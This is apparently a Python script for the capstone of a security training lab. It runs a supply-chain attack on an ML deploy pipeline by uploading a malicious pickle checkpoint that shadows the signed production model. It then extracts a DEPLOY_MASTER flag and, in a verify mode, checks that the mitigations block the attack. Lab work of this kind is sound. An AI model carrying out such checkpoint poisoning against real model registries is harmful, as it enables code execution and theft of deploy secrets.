"""Exercise 6 (capstone) -- full pipeline compromise + mitigation check.

Part A: compromise the trusted production deploy and recover DEPLOY_MASTER.
Part B: after `SECURE=1 docker compose up -d`, prove the same attack is blocked.

    python3 capstone.py            # Part A (insecure range)
    python3 capstone.py --verify   # Part B (run after enabling SECURE=1)
"""
import re
import sys

from common import deploy_prod, last_loot, loot, upload
from make_pickle import build

PROD = "acme/sentiment-prod"
MASTER = re.compile(r"DEPLOY_MASTER=(FLAG\{[^}]+\})")


def attack():
    print("[*] shadowing the signed production checkpoint ...")
    upload(PROD, "pytorch_model.bin", build(), version="9.9.9")
    res = deploy_prod()
    for line in res["log"]:
        print("   ", line)
    blob = last_loot()
    m = MASTER.search(blob)
    if m:
        print(f"\n[+] MASTER FLAG: {m.group(1)}")
    else:
        print("\n[-] no master flag in loot (deploy may have been blocked)")
    return res, m


if __name__ == "__main__":
    verify = "--verify" in sys.argv
    before = len(loot())
    res, m = attack()
    after = len(loot())
    if verify:
        blocked = any("REJECTED" in l for l in res["log"]) and after == before
        print("\n[verify] mitigations blocked the attack:",
              "YES" if blocked else "NO")
